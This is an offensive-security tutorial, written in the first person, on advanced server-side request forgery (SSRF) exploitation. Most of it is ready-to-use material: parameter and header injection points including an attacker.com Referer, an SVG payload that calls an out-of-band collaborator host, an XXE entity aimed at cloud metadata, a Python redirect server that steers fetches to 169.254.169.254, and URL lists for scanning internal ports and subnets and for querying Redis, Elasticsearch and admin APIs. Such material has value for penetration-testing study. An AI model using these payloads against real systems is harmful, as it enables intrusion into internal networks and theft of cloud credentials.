# SSRF - Advanced Exploitation

## Advanced SSRF Discovery

### Finding hidden SSRF parameters

Not all SSRF parameters are obvious. Look in:

```
# JSON request bodies
{"url": "https://...", "callback": "https://..."}

# XML bodies
<url>https://...</url>

# HTTP headers
Referer: https://attacker.com
X-Forwarded-For: 169.254.169.254
Host: internal-service.local

# Form fields after parsing
import_url=...
feed_url=...
```

### Indirect SSRF

Some apps don't take a URL directly but process a file that contains URLs — XML, SVG, HTML, PDF:

```xml
<!-- SVG with external reference (SSRF via SVG upload) -->
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <image href="http://xxxx.burpcollaborator.net/ssrf" />
</svg>
```

```xml
<!-- XXE-style SSRF (covered in XXE section) -->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/">]>
<foo>&xxe;</foo>
```

### SSRF via redirect chain

If the app follows HTTP redirects — set up a redirect on a server I control:

```python
# Server returns 302 redirect to internal target
from http.server import HTTPServer, BaseHTTPRequestHandler

class RedirectHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(302)
        self.send_header('Location', 'http://169.254.169.254/latest/meta-data/')
        self.end_headers()

HTTPServer(('0.0.0.0', 80), RedirectHandler).serve_forever()
```

```
?url=http://MY_SERVER/redirect
```

The app fetches my server, gets a 302 to the metadata endpoint, follows it — SSRF to internal resource.

---

## Scanning & Mapping Internal Network & Services

With confirmed SSRF, I can probe the internal network by changing the target IP and port.

### Port scanning via SSRF

```bash
# Test each port — different responses indicate open/closed/filtered
?url=http://127.0.0.1:22     # SSH
?url=http://127.0.0.1:80     # HTTP
?url=http://127.0.0.1:443    # HTTPS
?url=http://127.0.0.1:3306   # MySQL
?url=http://127.0.0.1:5432   # PostgreSQL
?url=http://127.0.0.1:6379   # Redis
?url=http://127.0.0.1:8080   # Alt HTTP
?url=http://127.0.0.1:9200   # Elasticsearch
?url=http://127.0.0.1:27017  # MongoDB
```

Response differences reveal open vs closed ports:
- Open port: response with content
- Closed port: connection refused error (different error message)
- Filtered: timeout

### Subnet scanning

```bash
# Scan a /24 subnet
for ip in $(seq 1 254); do
    echo "?url=http://10.0.0.$ip/"
done
# Use Burp Intruder with a numbers payload (1-254) on the last octet
```

### Interacting with internal services

```
# Redis (no auth) — can read all keys
?url=http://127.0.0.1:6379/   # HTTP response reveals Redis info

# Elasticsearch — list indices
?url=http://127.0.0.1:9200/_cat/indices

# Internal API
?url=http://10.0.0.5:8080/internal/admin
?url=http://10.0.0.5:8080/api/users
```

---


_@kayShahbaaz (kayn0x)_
